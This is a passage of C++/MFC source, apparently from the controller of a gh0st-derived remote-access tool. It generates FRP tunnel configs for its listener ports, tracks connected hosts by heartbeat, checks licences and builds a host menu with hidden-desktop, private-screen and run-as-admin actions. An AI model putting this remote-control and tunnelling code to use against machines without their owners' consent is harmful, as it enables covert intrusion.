        baseNoExt = baseNoExt.substr(0, baseNoExt.size() - 4);
    }

    // 删除旧的配置文件 (frpc.ini 会被重新生成，frpc.1.ini ~ frpc.N.ini 需要清理)
    DeleteFileA(basePath.c_str());
    for (int i = 1; i < 100; ++i) {
        std::string oldPath = baseNoExt + "." + std::to_string(i) + ".ini";
        if (GetFileAttributesA(oldPath.c_str()) != INVALID_FILE_ATTRIBUTES) {
            DeleteFileA(oldPath.c_str());
        } else {
            break;  // 文件不存在，后续也不会存在
        }
    }

    int serverPort = THIS_CFG.GetInt("frp", "server_port", 7000);
    std::string token = THIS_CFG.GetStr("frp", "token");
    auto ports = THIS_CFG.GetStr("settings", "ghost", "6543");
    auto arr = StringToVector(ports, ';');
    int fileServerPort = THIS_CFG.GetInt("settings", "WebSvrPort", -1);

    // 为每个服务端生成独立配置文件 (index=0 用 frpc.ini 保持兼容)
    for (size_t idx = 0; idx < servers.size(); ++idx) {
        std::string path = (idx == 0) ? basePath : baseNoExt + "." + std::to_string(idx) + ".ini";
        std::string logFile = (idx == 0) ? "./frpc.log" : "./frpc." + std::to_string(idx) + ".log";
        config cfg(path);
        cfg.SetStr("common", "server_addr", servers[idx]);
        cfg.SetInt("common", "server_port", serverPort);
        cfg.SetStr("common", "token", token);
        cfg.SetStr("common", "log_file", logFile);

        for (size_t i = 0; i < arr.size(); ++i) {
            auto tcp = BRAND_NET_PREFIX "-TCP-" + arr[i];
            cfg.SetStr(tcp, "type", "tcp");
            cfg.SetStr(tcp, "local_port", arr[i]);
            cfg.SetStr(tcp, "remote_port", arr[i]);
            cfg.SetStr(tcp, "proxy_protocol_version", "v2");  // 传递真实客户端 IP

            auto udp = BRAND_NET_PREFIX "-UDP-" + arr[i];
            cfg.SetStr(udp, "type", "udp");
            cfg.SetStr(udp, "local_port", arr[i]);
            cfg.SetStr(udp, "remote_port", arr[i]);
        }
        if (fileServerPort > 0) {
            std::string name = BRAND_NET_PREFIX "-WEB-" + std::to_string(fileServerPort);
            cfg.SetStr(name, "type", "tcp");
            cfg.SetInt(name, "local_port", fileServerPort);
            cfg.SetInt(name, "remote_port", fileServerPort);
            cfg.SetStr(name, "proxy_protocol_version", "v2");  // 传递真实客户端 IP
        }
    }
}

void CMy2015RemoteDlg::OnSysCommand(UINT nID, LPARAM lParam)
{
    if ((nID & 0xFFF0) == IDM_ABOUTBOX) {
        CAboutDlg dlgAbout;
        dlgAbout.DoModal();
    } else {
        __super::OnSysCommand(nID, lParam);
    }
}

// 如果向对话框添加最小化按钮，则需要下面的代码
//  来绘制该图标。对于使用文档/视图模型的 MFC 应用程序，
//  这将由框架自动完成。

void CMy2015RemoteDlg::OnPaint()
{
    if (IsIconic()) {
        CPaintDC dc(this); // 用于绘制的设备上下文

        SendMessage(WM_ICONERASEBKGND, reinterpret_cast<WPARAM>(dc.GetSafeHdc()), 0);

        // 使图标在工作区矩形中居中
        int cxIcon = GetSystemMetrics(SM_CXICON);
        int cyIcon = GetSystemMetrics(SM_CYICON);
        CRect rect;
        GetClientRect(&rect);
        int x = (rect.Width() - cxIcon + 1) / 2;
        int y = (rect.Height() - cyIcon + 1) / 2;

        // 绘制图标
        dc.DrawIcon(x, y, m_hIcon);
    } else {
        __super::OnPaint();
    }
}

//当用户拖动最小化窗口时系统调用此函数取得光标
//显示。
HCURSOR CMy2015RemoteDlg::OnQueryDragIcon()
{
    return static_cast<HCURSOR>(m_hIcon);
}

void CMy2015RemoteDlg::OnSize(UINT nType, int cx, int cy)
{
    __super::OnSize(nType, cx, cy);

    static UINT lastType = SIZE_RESTORED;
    if (SIZE_MINIMIZED==nType) {
        lastType = nType;
        return;
    }
    // 窗口大小类型变化时刷新列表（最小化还原、正常<->最大化切换）
    bool needRefresh = (lastType != nType);
    lastType = nType;

    EnterCriticalSection(&m_cs);
    if (m_CList_Online.m_hWnd!=NULL) { //（控件也是窗口因此也有句柄）
        CRect rc;
        rc.left = 1;          //列表的左坐标
        rc.top  = m_ToolBar.IsVisible() ? 80:1; //列表的上坐标
        rc.right  =  cx-1;    //列表的右坐标
        rc.bottom = cy-160;   //列表的下坐标
        m_GroupTab.MoveWindow(rc);

        CRect rcInside;
        m_GroupTab.GetClientRect(&rcInside);
        m_GroupTab.AdjustRect(FALSE, &rcInside);
        rcInside.bottom -= 1;
        m_CList_Online.MoveWindow(&rcInside);
        m_CList_Online.AdjustColumnWidths();
        if (needRefresh) {
            CListCtrlEx::ScopedEraseBkgnd scope(m_CList_Online);
            m_GroupTab.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN);
            m_CList_Online.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN | RDW_UPDATENOW);
        }
    }
    LeaveCriticalSection(&m_cs);

    if (m_CList_Message.m_hWnd!=NULL) {
        CRect rc;
        rc.left = 1;         //列表的左坐标
        rc.top = cy-160;     //列表的上坐标
        rc.right  = cx-1;    //列表的右坐标
        rc.bottom = cy-20;   //列表的下坐标
        m_CList_Message.MoveWindow(rc);
        if (needRefresh) {
            m_CList_Message.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN | RDW_UPDATENOW);
        }
        auto total = cx - 24;
        for(int i=0; i<g_Column_Count_Message; ++i) {        //遍历每一个列
            double Temp=g_Column_Data_Message[i].nWidth;     //得到当前列的宽度
            Temp/=g_Column_Message_Width;                    //看一看当前宽度占总长度的几分之几
            Temp*=total;                                     //用原来的长度乘以所占的几分之几得到当前的宽度
            int lenth=Temp;                                  //转换为int 类型
            m_CList_Message.SetColumnWidth(i,(lenth));        //设置当前的宽度
        }
    }

    if(m_StatusBar.m_hWnd!=NULL) {   //当对话框大小改变时 状态条大小也随之改变
        CRect Rect;
        Rect.top=cy-20;
        Rect.left=0;
        Rect.right=cx;
        Rect.bottom=cy;
        m_StatusBar.MoveWindow(Rect);
        // 4个分区：消息(自动拉伸)、FRP地址(250px)、运行统计(180px)、到期时间(180px)
        int paneExpire = m_strExpireDate.IsEmpty() ? 0 : 180;  // 无到期信息时隐藏
        // 优先显示上级 FRPC，其次显示本机 FRPS
        int paneFrp = 250;
        int paneRuntime = 180;
        int paneMsg = max(0, cx - paneFrp - paneRuntime - paneExpire - 20);
        m_StatusBar.SetPaneInfo(0, m_StatusBar.GetItemID(0), SBPS_STRETCH, paneMsg);
        m_StatusBar.SetPaneInfo(1, m_StatusBar.GetItemID(1), SBPS_NORMAL, paneFrp);
        m_StatusBar.SetPaneInfo(2, m_StatusBar.GetItemID(2), SBPS_NORMAL, paneRuntime);
        m_StatusBar.SetPaneInfo(3, m_StatusBar.GetItemID(3), SBPS_NORMAL, paneExpire);
    }

    if(m_ToolBar.m_hWnd!=NULL) {                //工具条
        CRect rc;
        rc.top=rc.left=0;
        rc.right=cx;
        rc.bottom=80;
        m_ToolBar.MoveWindow(rc);             //设置工具条大小位置
    }
}

void CMy2015RemoteDlg::OnExitSizeMove()
{
    __super::OnExitSizeMove();

    // 拖拽调整大小结束后刷新列表，避免残影
    if (m_CList_Online.m_hWnd != NULL) {
        CListCtrlEx::ScopedEraseBkgnd scope(m_CList_Online);
        m_CList_Online.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN | RDW_UPDATENOW);
    }
    if (m_CList_Message.m_hWnd != NULL) {
        m_CList_Message.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_ALLCHILDREN | RDW_UPDATENOW);
    }
    // 更新搜索栏位置（跟随主窗口移动/调整大小）
    if (m_pSearchBar && m_pSearchBar->GetSafeHwnd() && m_pSearchBar->IsWindowVisible()) {
        m_pSearchBar->UpdatePosition();
    }
}

LRESULT CMy2015RemoteDlg::OnPasswordCheck(WPARAM wParam, LPARAM lParam)
{
    static bool isChecking = false;
    if (isChecking)
        return S_OK;

    isChecking = true;
    if (!CheckValid(-1)) {
        KillTimer(TIMER_CHECK);
        m_nMaxConnection = 2;
        THIS_APP->UpdateMaxConnection(m_nMaxConnection);
        int tm = THIS_CFG.GetInt("settings", "Notify", 10);
        THIS_CFG.SetInt("settings", "Notify", tm - 1);
    }
    isChecking = false;
    return S_OK;
}

void CMy2015RemoteDlg::OnTimer(UINT_PTR nIDEvent)
{
    if (nIDEvent == TIMER_CHECK) {
        static int count = 0;
        static std::string eventName = EventName();
        HANDLE hEvent = OpenEventA(SYNCHRONIZE, FALSE, eventName.c_str());
        if (hEvent) {
            SAFE_CLOSE_HANDLE(hEvent);
        } else if (++count == 10) {
            THIS_APP->UpdateMaxConnection(count);
        }
        if (!m_superPass.empty()) {
#ifndef _DEBUG
            Mprintf(">>> Timer is killed <<<\n");
            KillTimer(nIDEvent);
            std::string masterHash = GetMasterHash();
            if (GetUpperHash() != GetPwdHash())
                THIS_CFG.SetStr("settings", "superAdmin", m_superPass);
            if (GetPwdHash() == masterHash)
                THIS_CFG.SetStr("settings", "HMAC", genHMAC(masterHash, m_superPass));
            return;
#endif
        }
        PostMessageA(WM_PASSWORDCHECK);
    }
    if (nIDEvent == TIMER_CLOSEWND) {
        DeletePopupWindow();
    }
    if (nIDEvent == TIMER_CLEAR_BALLOON) {
        KillTimer(TIMER_CLEAR_BALLOON);

        // 清除气球通知
        NOTIFYICONDATA nid = m_Nid;
        nid.cbSize = sizeof(NOTIFYICONDATA);
        nid.uFlags = NIF_INFO;
        nid.szInfo[0] = '\0';
        nid.szInfoTitle[0] = '\0';
        Shell_NotifyIcon(NIM_MODIFY, &nid);
    }
    if (nIDEvent == TIMER_HEARTBEAT_CHECK && m_settings.ReportInterval > 0) {
        CheckHeartbeat();
    }
    if (nIDEvent == TIMER_REFRESH_LIST) {
        CLock L(m_cs);
        bool hasOffline = !m_PendingOffline.empty();
        bool hasListChange = !m_PendingOnline.empty() || hasOffline;

        // 有上下线事件时，禁用重绘以减少闪烁
        if (hasListChange) {
            m_CList_Online.SetRedraw(FALSE);
        }

        // 处理下线事件 - 虚拟列表不需要 DeleteItem，m_HostList 已在 OnUserOfflineMsg 中更新
        if (!m_PendingOffline.empty()) {
            m_PendingOffline.clear();
        }

        // 处理上线事件 - 虚拟列表只需更新计数
        if (!m_PendingOnline.empty()) {
            m_PendingOnline.clear();
        }

        // 虚拟列表：重建过滤索引并更新项目计数
        if (hasListChange) {
            RebuildFilteredIndices();
            m_CList_Online.SetItemCountExV((int)m_FilteredIndices.size(), LVSICF_NOINVALIDATEALL | LVSICF_NOSCROLL);
        }

        // 恢复重绘 - 虚拟列表只需刷新可见区域的变化行
        if (hasListChange) {
            m_CList_Online.SetRedraw(TRUE);
            int totalCount = (int)m_FilteredIndices.size();
            if (totalCount == 0) {
                // 列表变空时，强制重绘整个列表以清除残留项
                m_CList_Online.Invalidate();
            } else {
                // 只需刷新可见范围内的行
                int topIdx = m_CList_Online.GetTopIndex();
                int visibleCount = m_CList_Online.GetCountPerPage();
                int bottomIdx = min(topIdx + visibleCount, totalCount - 1);
                if (bottomIdx >= topIdx) {
                    m_CList_Online.RedrawItems(topIdx, bottomIdx);
                }
            }

            // 更新状态栏主机数量
            CString strStatusMsg;
            strStatusMsg.FormatL("有%d个主机在线", (int)m_FilteredIndices.size());
            strStatusMsg += CString("[Total: ") + std::to_string(m_HostList.size()).c_str() + "]";
            m_StatusBar.SetPaneText(0, strStatusMsg);
        }

        // 处理心跳更新 - 虚拟列表批量刷新（仅刷新变化行，无闪烁）
        if (!m_DirtyClients.empty()) {
            int minIdx = INT_MAX, maxIdx = -1;
            for (uint64_t id : m_DirtyClients) {
                auto it = m_ClientIndex.find(id);
                if (it != m_ClientIndex.end()) {
                    size_t hostIdx = it->second;
                    // 在过滤索引中查找显示位置
                    for (size_t fi = 0; fi < m_FilteredIndices.size(); ++fi) {
                        if (m_FilteredIndices[fi] == hostIdx) {
                            int idx = (int)fi;
                            if (idx < minIdx) minIdx = idx;
                            if (idx > maxIdx) maxIdx = idx;
                            break;
                        }
                    }
                }
            }
            // 一次性刷新整个范围
            if (maxIdx >= 0) {
                m_CList_Online.RedrawItems(minIdx, maxIdx);
            }
            m_DirtyClients.clear();
        }

        // 批量通知 Web 客户端设备变化（独立于 m_DirtyClients）
        if (WebService().IsRunning()) {
            WebService().FlushDeviceChanges();
        }
    }
    if (nIDEvent == TIMER_STATUSBAR_UPDATE) {
        UpdateStatusBarStats();
    }
    if (nIDEvent == TIMER_STATUSBAR_INIT) {
        KillTimer(TIMER_STATUSBAR_INIT);  // 只执行一次
        // 强制重新计算状态栏分区宽度
        CRect rc;
        GetClientRect(&rc);
        OnSize(SIZE_RESTORED, rc.Width(), rc.Height());
    }

    __super::OnTimer(nIDEvent);
}

void CMy2015RemoteDlg::CheckHeartbeat()
{
    CLock lock(m_cs);
    auto now = time(0);
    int HEARTBEAT_TIMEOUT = max(60, m_settings.ReportInterval * 3);

    // 收集需要删除的 context（避免遍历时修改 vector）
    std::vector<context*> toRemove;
    for (context* ContextObject : m_HostList) {
        if (now - ContextObject->GetLastHeartbeat() > HEARTBEAT_TIMEOUT) {
            toRemove.push_back(ContextObject);
        }
    }

    // 批量删除
    for (context* ContextObject : toRemove) {
        auto host = ContextObject->GetAdditionalData(RES_CLIENT_PUBIP);
        host = host.IsEmpty() ? std::to_string(ContextObject->GetClientID()).c_str() : host;
        Mprintf("Client %s[%llu] heartbeat timeout!!! \n", host, ContextObject->GetClientID());
        if (m_needNotify)
            PostMessageA(WM_SHOWNOTIFY, (WPARAM)new CharMsg(_TR("主机掉线")),
                     (LPARAM)new CharMsg(_TR("主机长时间无心跳: ") + host));
        PostMessageA(WM_SHOWMESSAGE, (WPARAM)new CharMsg(_TR("[主机下线] 主机长时间无心跳: ") + host), NULL);
        Mprintf("主机 %s[%llu]心跳超时\n", host, ContextObject->GetClientID());

        int port = ContextObject->GetPort();
        RemoveFromHostList(ContextObject);

        // 从待上线队列中移除（防止定时器访问已释放的 context）
        auto pit = std::find(m_PendingOnline.begin(), m_PendingOnline.end(), ContextObject);
        if (pit != m_PendingOnline.end()) {
            m_PendingOnline.erase(pit);
        }
        ContextObject->CancelIO();
        // 使用延迟队列删除，由定时器统一处理刷新
        m_PendingOffline.push_back(port);
    }
}

// 更新状态栏统计信息（MTBF/运行时长、到期时间）
void CMy2015RemoteDlg::UpdateStatusBarStats()
{
    if (!m_StatusBar.GetSafeHwnd())
        return;

    CString strRuntime, strExpire;

    // === 分区1：运行统计 ===
    if (m_runNormal == 1) {
        // 普通模式：显示程序运行时长
        ULONGLONG uptime = GetTickCount64() - m_ullStartTime;
        ULONGLONG seconds = uptime / 1000;
        ULONGLONG minutes = seconds / 60;
        ULONGLONG hours = minutes / 60;
        ULONGLONG days = hours / 24;
        hours %= 24;
        minutes %= 60;

        CString strTime;
        if (days > 0)
            strTime.Format(_T("%llud %lluh"), days, hours);
        else if (hours > 0)
            strTime.Format(_T("%lluh %llum"), hours, minutes);
        else
            strTime.Format(_T("%llum"), minutes);
        strRuntime = _TR("运行:") + CString(_T(" ")) + strTime;
    } else {
        // 服务模式：显示 MTBF 统计
        int crashCount = THIS_CFG.GetInt(CFG_CRASH_SECTION, CFG_CRASH_COUNT, 0);
        int startCount = THIS_CFG.GetInt(CFG_CRASH_SECTION, CFG_CRASH_STARTS, 0);
        std::string totalStr = THIS_CFG.GetStr(CFG_CRASH_SECTION, CFG_CRASH_TOTAL_RUN_MS, "0");
        ULONGLONG totalRunMs = _strtoui64(totalStr.c_str(), NULL, 10);

        // 加上当前会话的运行时间
        totalRunMs += (GetTickCount64() - m_ullStartTime);

        if (crashCount > 0) {
            // 有崩溃记录：显示 MTBF 和失败率
            ULONGLONG mtbfMs = totalRunMs / crashCount;
            ULONGLONG mtbfHours = mtbfMs / (1000 * 60 * 60);
            ULONGLONG mtbfDays = mtbfHours / 24;
            mtbfHours %= 24;

            double failRate = (startCount > 0) ? (double)crashCount / startCount * 100.0 : 0;

            if (mtbfDays > 0)
                strRuntime.Format(_T("MTBF: %llud%lluh | %.1f%%"), mtbfDays, mtbfHours, failRate);
            else
                strRuntime.Format(_T("MTBF: %lluh | %.1f%%"), mtbfHours, failRate);
        } else {
            // 无崩溃记录：显示累计运行时间
            ULONGLONG hours = totalRunMs / (1000 * 60 * 60);
            ULONGLONG days = hours / 24;
            hours %= 24;

            CString strTime;
            if (days > 0)
                strTime.Format(_T("%llud%lluh"), days, hours);
            else
                strTime.Format(_T("%lluh"), hours);
            strRuntime = _TR("运行:") + CString(_T(" ")) + strTime + _T(" ") + _TR("(无崩溃)");
        }
    }
    // === 分区1：FRP 地址 ===
    // 优先显示上级配置的 FRPC，其次显示本机 FRPS
    CString strFrpDisplay = m_strFrpAddr;
    if (strFrpDisplay.IsEmpty()) {
        // 没有上级 FRP 配置，检查本机是否配置了 FRPS
        if (CFrpsForSubDlg::IsFrpsConfigured()) {
            FrpsConfig frpsCfg = CFrpsForSubDlg::GetFrpsConfig();
            if (frpsCfg.localFrps) {
                strFrpDisplay.Format(_T("FRPS %s:%d"), m_localPublicIP.empty() ? 
                    m_localPrivateIP.c_str() : m_localPublicIP.c_str(), frpsCfg.port);
            } else {
                strFrpDisplay.Format(_T("FRPS %hs:%d"), frpsCfg.server.c_str(), frpsCfg.port);
            }
        }
        else if (m_settings.UsingFRPProxy) {
            strFrpDisplay.Format(_T("%s:%d"), THIS_CFG.GetStr("settings", "master").c_str(),
                THIS_CFG.Get1Int("settings", "ghost", ';', 6543));
        }
        else if (!m_localPublicIP.empty()) {
            strFrpDisplay.Format(_T("WAN %s:%d"), m_localPublicIP.c_str(), THIS_CFG.Get1Int("settings", "ghost", ';', 6543));
        }
        else {
            strFrpDisplay.Format(_T("LAN %s:%d"), m_localPrivateIP.c_str(), THIS_CFG.Get1Int("settings", "ghost", ';', 6543));
        }
    }
    // 根据是否有内容设置分区宽度
    int paneFrpWidth =  250;
    m_StatusBar.SetPaneInfo(1, m_StatusBar.GetItemID(1), SBPS_NORMAL, paneFrpWidth);
    m_StatusBar.SetPaneText(1, strFrpDisplay);

    m_StatusBar.SetPaneText(2, strRuntime);

    // === 分区3：到期时间 ===
    // 定期刷新到期时间（每 5 分钟从配置重新读取，以便反映上级延展）
    static ULONGLONG lastExpireRefresh = 0;
    ULONGLONG now = GetTickCount64();
    if (now - lastExpireRefresh > 5 * 60 * 1000) {  // 5 分钟
        lastExpireRefresh = now;
        std::string pwd = THIS_CFG.GetStr("settings", "Password", "");
        if (!pwd.empty()) {
            std::string expireDate = ParseExpireDateFromPasscode(pwd);
            m_strExpireDate = expireDate.c_str();
        }
    }

    if (!m_strExpireDate.IsEmpty()) {
        // 解析到期日期 (YYYYMMDD)
        int year = _ttoi(m_strExpireDate.Left(4));
        int month = _ttoi(m_strExpireDate.Mid(4, 2));
        int day = _ttoi(m_strExpireDate.Mid(6, 2));

        // 计算剩余天数（包含今天）
        SYSTEMTIME stExpire = {0}, stNow = {0};
        stExpire.wYear = (WORD)year;
        stExpire.wMonth = (WORD)month;
        stExpire.wDay = (WORD)day;
        GetLocalTime(&stNow);
        // 归一化到当天 00:00:00，只比较日期部分
        stNow.wHour = stNow.wMinute = stNow.wSecond = stNow.wMilliseconds = 0;

        FILETIME ftExpire, ftNow;
        SystemTimeToFileTime(&stExpire, &ftExpire);
        SystemTimeToFileTime(&stNow, &ftNow);

        ULARGE_INTEGER uliExpire, uliNow;
        uliExpire.LowPart = ftExpire.dwLowDateTime;
        uliExpire.HighPart = ftExpire.dwHighDateTime;
        uliNow.LowPart = ftNow.dwLowDateTime;
        uliNow.HighPart = ftNow.dwHighDateTime;

        // FILETIME 单位是 100ns，转换为天数，+1 包含到期当天
        LONGLONG diffDays = (LONGLONG)(uliExpire.QuadPart - uliNow.QuadPart) / (10000000LL * 60 * 60 * 24) + 1;

        if (diffDays <= 0) {
            strExpire = _TR("已过期");
        } else {
            CString strDate, strDays;
            strDate.Format(_T("%04d-%02d-%02d"), year, month, day);
            strDays.Format(_T("(%lld"), diffDays);
            strExpire = _TR("到期:") + CString(_T(" ")) + strDate + _T(" ") + strDays + _TR("天") + _T(")");
        }
        m_StatusBar.SetPaneText(3, strExpire);
    }
}

void CMy2015RemoteDlg::DeletePopupWindow(BOOL bForce)
{
    if (!m_pFloatingTip)
        return;

    if (!bForce && ::IsWindow(m_pFloatingTip->GetSafeHwnd())) {
        CPoint pt;
        GetCursorPos(&pt);
        CRect rc;
        m_pFloatingTip->GetWindowRect(&rc);

        if (rc.PtInRect(pt))
            return;  // 鼠标还在窗口上，继续等待
    }

    if (::IsWindow(m_pFloatingTip->GetSafeHwnd()))
        m_pFloatingTip->DestroyWindow();

    SAFE_DELETE(m_pFloatingTip);
    KillTimer(TIMER_CLOSEWND);
}


void CMy2015RemoteDlg::OnClose()
{
    // 隐藏窗口而不是关闭
    ShowWindow(SW_HIDE);
	if (m_pSearchBar && m_pSearchBar->GetSafeHwnd()) {
        m_pSearchBar->ShowWindow(SW_HIDE);
    }
    Mprintf("======> Hide\n");
}

void CMy2015RemoteDlg::Release()
{
    Mprintf("======> Release\n");

    // 设置全局退出标志，通知所有分离线程停止
    g_bAppExiting = true;

    // Stop Web Remote Control service
    if (WebService().IsRunning()) {
        Mprintf("Stopping WebService...\n");
        WebService().Stop();
    }

    UninitFileUpload();
    DeletePopupWindow(TRUE);
    isClosed = TRUE;
    ShowWindow(SW_HIDE);

    Shell_NotifyIcon(NIM_DELETE, &m_Nid);

    BYTE bToken = CLIENT_EXIT_WITH_SERVER ? COMMAND_BYE : SERVER_EXIT;
    EnterCriticalSection(&m_cs);
    for (auto i=m_HostList.begin(); i!=m_HostList.end(); ++i) {
        context* ContextObject = *i;
        ContextObject->Send2Client(&bToken, sizeof(BYTE));
        ContextObject->Destroy();
    }
    LeaveCriticalSection(&m_cs);
    m_ClientMap->SaveToFile(GetDbPath());
    if (m_pClientListDlg != nullptr && ::IsWindow(m_pClientListDlg->GetSafeHwnd())) {
        // 关键：调用 DestroyWindow，它会触发窗口的关闭和销毁流程
        m_pClientListDlg->DestroyWindow();

        // 注意：如果你在对话框的 PostNcDestroy 里写了 delete this;
        // 那么此时不要再 delete m_pClientListDlg，只需将指针置 NULL 即可
        m_pClientListDlg = nullptr;
    }
    if (m_pLicenseDlg != nullptr) {
        if (::IsWindow(m_pLicenseDlg->GetSafeHwnd())) {
            m_pLicenseDlg->DestroyWindow();
        }
        delete m_pLicenseDlg;
        m_pLicenseDlg = nullptr;
    }
    Sleep(500);
    StopAllFrpClients();
#ifdef _WIN64
    StopLocalFrpsServer();  // 停止本地 FRPS 服务器
#endif
    StopFrpcAuto();  // 停止 FRP 自动代理

    THIS_APP->Destroy();
    SAFE_DELETE(m_gridDlg);
    g_2015RemoteDlg = NULL;
    SetEvent(m_hExit);
    SAFE_CLOSE_HANDLE(m_hExit);
    m_hExit = NULL;
    Sleep(500);
    SAFE_DELETE(m_IPConverter);

    timeEndPeriod(1);
}

int CALLBACK CMy2015RemoteDlg::CompareFunction(LPARAM lParam1, LPARAM lParam2, LPARAM lParamSort)
{
    auto* pSortInfo = reinterpret_cast<std::pair<int, bool>*>(lParamSort);
    int nColumn = pSortInfo->first;
    bool bAscending = pSortInfo->second;

    // 获取列值
    CONTEXT_OBJECT* context1 = (CONTEXT_OBJECT*)lParam1;
    CONTEXT_OBJECT* context2 = (CONTEXT_OBJECT*)lParam2;
    CString s1 = context1->GetClientData(nColumn);
    CString s2 = context2->GetClientData(nColumn);

    int result = s1 > s2 ? 1 : -1;
    return bAscending ? result : -result;
}

void CMy2015RemoteDlg::SortByColumn(int nColumn)
{
    static int m_nSortColumn = 0;
    static bool m_bSortAscending = false;
    if (nColumn == m_nSortColumn) {
        // 如果点击的是同一列，切换排序顺序
        m_bSortAscending = !m_bSortAscending;
    } else {
        // 否则，切换到新列并设置为升序
        m_nSortColumn = nColumn;
        m_bSortAscending = true;
    }

    // 虚拟列表：对数据源进行排序
    EnterCriticalSection(&m_cs);
    int col = m_nSortColumn;
    bool asc = m_bSortAscending;
    std::sort(m_HostList.begin(), m_HostList.end(),
        [col, asc](context* a, context* b) {
            CString s1 = a ? a->GetClientData(col) : "";
            CString s2 = b ? b->GetClientData(col) : "";
            int result = s1.Compare(s2);
            return asc ? (result < 0) : (result > 0);
        });

    // 重建索引映射
    m_ClientIndex.clear();
    for (size_t i = 0; i < m_HostList.size(); ++i) {
        if (m_HostList[i]) {
            m_ClientIndex[m_HostList[i]->GetClientID()] = i;
        }
    }
    // 重建过滤索引
    RebuildFilteredIndices();
    LeaveCriticalSection(&m_cs);

    // 刷新列表
    m_CList_Online.Invalidate();
}

void CMy2015RemoteDlg::OnHdnItemclickList(NMHDR* pNMHDR, LRESULT* pResult)
{
    LPNMHEADER pNMHeader = reinterpret_cast<LPNMHEADER>(pNMHDR);
    int nColumn = pNMHeader->iItem; // 获取点击的列索引
    SortByColumn(nColumn);          // 调用排序函数
    *pResult = 0;
}

// 虚拟列表数据回调 - 当列表需要显示某行某列的数据时调用
void CMy2015RemoteDlg::OnGetDispInfo(NMHDR* pNMHDR, LRESULT* pResult)
{
    NMLVDISPINFO* pDispInfo = reinterpret_cast<NMLVDISPINFO*>(pNMHDR);
    LVITEM* pItem = &pDispInfo->item;
    int iItem = pItem->iItem;

    // 加锁保护 m_FilteredIndices 和 m_HostList 访问
    CLock lock(m_cs);

    // 边界检查（使用过滤后的索引）
    if (iItem < 0 || iItem >= (int)m_FilteredIndices.size()) {
        *pResult = 0;
        return;
    }

    // 通过过滤索引获取实际的 context
    size_t realIdx = m_FilteredIndices[iItem];
    if (realIdx >= m_HostList.size()) {
        *pResult = 0;
        return;
    }

    context* ctx = m_HostList[realIdx];
    if (!ctx) {
        *pResult = 0;
        return;
    }

    // 提供文本数据
    if (pItem->mask & LVIF_TEXT) {
        CString text;
        int nCol = pItem->iSubItem;

        // 备注列特殊处理
        if (nCol == ONLINELIST_COMPUTER_NAME) {
            CString note = m_ClientMap->GetClientMapData(ctx->GetClientID(), MAP_NOTE);
            text = !note.IsEmpty() ? note : ctx->GetClientData(nCol);
        } else {
            text = ctx->GetClientData(nCol);
            if (text.IsEmpty()) text = "?";
        }

        lstrcpyn(pItem->pszText, text, pItem->cchTextMax);
    }

    *pResult = 0;
}

void CMy2015RemoteDlg::OnNMRClickOnline(NMHDR *pNMHDR, LRESULT *pResult)
{
    LPNMITEMACTIVATE pNMItemActivate = reinterpret_cast<LPNMITEMACTIVATE>(pNMHDR);

    //弹出菜单

    CMenu	Menu;
    Menu.LoadMenu(IDR_MENU_LIST_ONLINE);               //加载菜单资源   资源和类对象关联
    TranslateMenu(&Menu);
    CMenu* SubMenu = Menu.GetSubMenu(0);

    CPoint	Point;
    GetCursorPos(&Point);

    Menu.SetMenuItemBitmaps(ID_ONLINE_MESSAGE, MF_BYCOMMAND, &m_bmOnline[0], &m_bmOnline[0]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_UPDATE, MF_BYCOMMAND, &m_bmOnline[1], &m_bmOnline[1]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_DELETE, MF_BYCOMMAND, &m_bmOnline[2], &m_bmOnline[2]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_SHARE, MF_BYCOMMAND, &m_bmOnline[3], &m_bmOnline[3]);
    Menu.SetMenuItemBitmaps(ID_MAIN_PROXY, MF_BYCOMMAND, &m_bmOnline[4], &m_bmOnline[4]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_HOSTNOTE, MF_BYCOMMAND, &m_bmOnline[5], &m_bmOnline[5]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_VIRTUAL_DESKTOP, MF_BYCOMMAND, &m_bmOnline[6], &m_bmOnline[6]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_GRAY_DESKTOP, MF_BYCOMMAND, &m_bmOnline[7], &m_bmOnline[7]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_REMOTE_DESKTOP, MF_BYCOMMAND, &m_bmOnline[8], &m_bmOnline[8]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_H264_DESKTOP, MF_BYCOMMAND, &m_bmOnline[9], &m_bmOnline[9]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_AUTHORIZE, MF_BYCOMMAND, &m_bmOnline[10], &m_bmOnline[10]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_UNAUTHORIZE, MF_BYCOMMAND, &m_bmOnline[11], &m_bmOnline[11]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_ASSIGN_TO, MF_BYCOMMAND, &m_bmOnline[12], &m_bmOnline[12]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_ADD_WATCH, MF_BYCOMMAND, &m_bmOnline[13], &m_bmOnline[13]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_LOGIN_NOTIFY, MF_BYCOMMAND, &m_bmOnline[20], &m_bmOnline[20]);
    // Disable login notify menu if PowerShell is not available
    if (!GetNotifyManager().IsPowerShellAvailable()) {
        Menu.EnableMenuItem(ID_ONLINE_LOGIN_NOTIFY, MF_BYCOMMAND | MF_GRAYED);
    }
    Menu.SetMenuItemBitmaps(ID_ONLINE_RUN_AS_ADMIN, MF_BYCOMMAND, &m_bmOnline[14], &m_bmOnline[14]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_UNINSTALL, MF_BYCOMMAND, &m_bmOnline[15], &m_bmOnline[15]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_PRIVATE_SCREEN, MF_BYCOMMAND, &m_bmOnline[16], &m_bmOnline[16]);
    Menu.SetMenuItemBitmaps(ID_ONLINE_REGROUP, MF_BYCOMMAND, &m_bmOnline[17], &m_bmOnline[17]);
